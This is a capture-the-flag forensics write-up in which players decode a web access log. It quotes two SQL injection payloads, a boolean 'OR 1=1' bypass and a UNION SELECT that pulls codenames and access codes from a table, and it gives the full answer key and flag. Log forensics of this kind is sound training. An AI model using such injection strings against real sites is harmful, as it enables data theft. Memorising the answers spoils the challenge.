# Logs 1

**Category:** Forensics  
**Points:** 75  
**Author:** cortex

## Description

Now armed with deeper access, the machines are siphoning classified files from our secondary gateway. Parse Tank's isolated web logs to recover what they extracted before we cut the hardline.

## Connection

```
nc <host> 2001
```

## Files

Given to players:

- `access.log`

Author files (not given to players):

- `docker/ (Dockerfile, docker-compose.yml, launch.sh, quest.sh, ynetd)`
- `flag.txt`

## Solution

The service asks the questions one after another. It shows a format hint (`*` for every letter or digit) and allows 3 wrong attempts per question. Answers are not case-sensitive.

URL-decode the three requests in `access.log`:

```
GET /profile.php?user=morpheus
GET /profile.php?user=morpheus' OR 1=1--
GET /profile.php?user=morpheus' UNION SELECT null,codename,access_code FROM resistance_agents--
```

| # | Question | Answer |
|---|----------|--------|
| 1 | IP of the attacker | `192.168.1.45` |
| 2 | Targeted file/script | `profile.php` |
| 3 | SQLi syntax that changes the boolean condition | `' OR 1=1--` |
| 4 | Database/table the data was stolen from | `resistance_agents` |
| 5 | Columns exfiltrated in the third request | `codename && access_code` |

## Flag

```
cr4ckout{r3s1st3nc3_4g3ntss_r34lly_n33d3d_y0ur_h3lppp!!}
```
